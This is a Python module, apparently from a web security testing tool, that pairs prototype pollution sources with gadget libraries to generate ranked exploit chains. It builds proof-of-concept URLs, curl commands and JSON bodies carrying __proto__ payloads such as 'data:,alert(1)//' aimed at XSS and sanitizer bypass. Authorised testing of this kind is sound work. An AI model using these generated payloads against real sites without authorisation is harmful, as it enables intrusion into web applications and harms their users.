"""
Chain Builder
-------------
Correlates PP source libraries with gadget libraries to produce
exploitable chains with full PoC payloads.

A "chain" is: vulnerable_parser + gadget_library = XSS/RCE

The chain builder:
  1. Accepts a DetectionResult (which libraries are loaded)
  2. Looks up known PP sources and gadgets
  3. Produces fully-formed PoC URLs and JSON bodies
  4. Ranks chains by severity
"""

from __future__ import annotations

import json
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

_DATA_DIR = Path(__file__).parent.parent / "payloads"


# ── Dataclasses ───────────────────────────────────────────────────────────────

@dataclass
class Chain:
    """A complete exploitable prototype pollution chain."""
    chain_id:        str
    source_id:       str       # which pp_source (query parser)
    gadget_id:       str       # which gadget library
    source_library:  str
    gadget_library:  str
    gadget_name:     str
    impact:          str       # XSS | SSPP | sanitizer_bypass | cookie_injection
    severity:        str       # CRITICAL | HIGH | MEDIUM
    payload_param:   str       # e.g. __proto__[url][]
    payload_value:   str       # e.g. data:,alert(1)//
    detection_param: str       # e.g. __proto__[pptest]=sentinel (to confirm PP first)
    poc_url:         str       = ""
    poc_json:        str       = ""
    poc_curl:        str       = ""
    description:     str       = ""
    versions:        str       = "all"
    cve:             str | None = None
    notes:           str       = ""

    def build_poc(self, base_url: str, sentinel: str = "pp_test1337") -> "Chain":
        """Populate poc_url and poc_curl fields."""
        # Detection URL (confirms PP)
        det_url = self._append_param(base_url, self.detection_param, sentinel)

        # Exploitation URL (XSS / impact)
        exp_url = self._append_param(base_url, self.payload_param, self.payload_value)

        self.poc_url  = exp_url
        self.poc_curl = (
            f"# 1. Confirm PP:\ncurl -sk '{det_url}'\n\n"
            f"# 2. Exploit:\ncurl -sk '{exp_url}'\n\n"
            f"# 3. Browser PoC:\n# Open in browser: {exp_url}"
        )

        # JSON PoC if applicable
        if self.source_id in ("json_body",):
            body = {"__proto__": {self.payload_param.split("[")[-1].rstrip("]"): self.payload_value}}
            self.poc_json = json.dumps(body, indent=2)

        return self

    @staticmethod
    def _append_param(url: str, param: str, value: str) -> str:
        parsed    = urllib.parse.urlparse(url)
        existing  = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        existing[param] = [value]
        new_query = urllib.parse.urlencode(existing, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))


@dataclass
class ChainReport:
    chains:        list[Chain]        = field(default_factory=list)
    critical:      list[Chain]        = field(default_factory=list)
    high:          list[Chain]        = field(default_factory=list)
    medium:        list[Chain]        = field(default_factory=list)

    @property
    def total(self) -> int:
        return len(self.chains)

    @property
    def exploitable(self) -> bool:
        return bool(self.critical or self.high)


# ── Severity matrix ───────────────────────────────────────────────────────────

_SEVERITY_BY_IMPACT: dict[str, str] = {
    "XSS":                "CRITICAL",
    "sanitizer_bypass":   "CRITICAL",
    "SSPP":               "HIGH",
    "script_injection":   "CRITICAL",
    "cookie_injection":   "HIGH",
    "config_hijack":      "HIGH",
    "prototype_pollution": "MEDIUM",
}


# ── Chain Builder ─────────────────────────────────────────────────────────────

class ChainBuilder:
    """
    Builds complete exploit chains from detected libraries.
    """

    def __init__(self) -> None:
        self._pp_sources: list[dict[str, Any]] = json.loads(
            (_DATA_DIR / "pp_sources.json").read_text()
        )
        self._gadgets: list[dict[str, Any]] = json.loads(
            (_DATA_DIR / "gadgets.json").read_text()
        )
        self._source_map  = {s["id"]: s for s in self._pp_sources}
        self._gadget_map  = {g["id"]: g for g in self._gadgets}

    # ── Public API ────────────────────────────────────────────────────────────

    def build(
        self,
        pp_source_ids: list[str],
        gadget_ids:    list[str],
        base_url:      str = "https://target.example.com/",
        sentinel:      str = "pp_test1337",
    ) -> ChainReport:
        """
        Build all possible exploit chains given detected source + gadget IDs.
        """
        report = ChainReport()

        for src_id in pp_source_ids:
            source = self._source_map.get(src_id)
            if not source:
                continue

            detection_param = self._best_detection_param(source)

            for gad_id in gadget_ids:
                gadget = self._gadget_map.get(gad_id)
                if not gadget:
                    continue

                for g in gadget.get("gadgets", []):
                    chain = Chain(
                        chain_id=f"{src_id}__{gad_id}__{g['name']}",
                        source_id=src_id,
                        gadget_id=gad_id,
                        source_library=source["library"],
                        gadget_library=gadget["library"],
                        gadget_name=g["name"],
                        impact=gadget.get("impact", "XSS"),
                        severity=_SEVERITY_BY_IMPACT.get(
                            gadget.get("impact", "XSS"), "MEDIUM"
                        ),
                        payload_param=g["payload_param"],
                        payload_value=g.get("payload_value", "data:,alert(1)//"),
                        detection_param=detection_param,
                        description=g.get("description", ""),
                        versions=g.get("versions", "all"),
                        cve=source.get("cve"),
                        notes=g.get("trigger", ""),
                    ).build_poc(base_url, sentinel)

                    report.chains.append(chain)

        # Rank chains
        report.critical = [c for c in report.chains if c.severity == "CRITICAL"]
        report.high     = [c for c in report.chains if c.severity == "HIGH"]
        report.medium   = [c for c in report.chains if c.severity == "MEDIUM"]

        # Sort: critical first, then by gadget_library name
        report.chains.sort(key=lambda c: (0 if c.severity == "CRITICAL" else 1 if c.severity == "HIGH" else 2, c.gadget_library))

        return report

    def build_from_confirmed_pollution(
        self,
        confirmed_url:   str,
        polluted_param:  str,
        gadget_ids:      list[str],
        base_url:        str,
        sentinel:        str = "pp_test1337",
    ) -> ChainReport:
        """
        When PP is confirmed (polluted_param worked), build gadget chains.
        No need to enumerate pp_sources — PP is already proven.
        """
        report = ChainReport()

        for gad_id in gadget_ids:
            gadget = self._gadget_map.get(gad_id)
            if not gadget:
                continue

            for g in gadget.get("gadgets", []):
                chain = Chain(
                    chain_id=f"confirmed__{gad_id}__{g['name']}",
                    source_id="confirmed",
                    gadget_id=gad_id,
                    source_library=f"Confirmed via: {polluted_param}",
                    gadget_library=gadget["library"],
                    gadget_name=g["name"],
                    impact=gadget.get("impact", "XSS"),
                    severity=_SEVERITY_BY_IMPACT.get(gadget.get("impact", "XSS"), "MEDIUM"),
                    payload_param=g["payload_param"],
                    payload_value=g.get("payload_value", "data:,alert(1)//"),
                    detection_param=polluted_param,
                    description=g.get("description", ""),
                    versions=g.get("versions", "all"),
                    notes=g.get("trigger", ""),
                ).build_poc(base_url, sentinel)

                report.chains.append(chain)

        report.critical = [c for c in report.chains if c.severity == "CRITICAL"]
        report.high     = [c for c in report.chains if c.severity == "HIGH"]
        report.medium   = [c for c in report.chains if c.severity == "MEDIUM"]
        report.chains.sort(key=lambda c: (
            0 if c.severity == "CRITICAL" else 1 if c.severity == "HIGH" else 2
        ))
        return report

    def all_known_chains(self) -> list[tuple[str, str, str]]:
        """List all theoretically possible (source, gadget, impact) combinations."""
        out = []
        for src in self._pp_sources:
            for gad in self._gadgets:
                for g in gad.get("gadgets", []):
                    out.append((src["id"], gad["id"], gad.get("impact", "XSS")))
        return out

    # ── Helpers ───────────────────────────────────────────────────────────────

    @staticmethod
    def _best_detection_param(source: dict[str, Any]) -> str:
        """Pick the most reliable detection payload parameter for a source."""
        payloads = source.get("payloads", [])
        # Prefer bracket_proto over others
        for p in payloads:
            if p.get("notation") == "bracket_proto":
                return p["param"]
        return payloads[0]["param"] if payloads else "__proto__[pptest]"
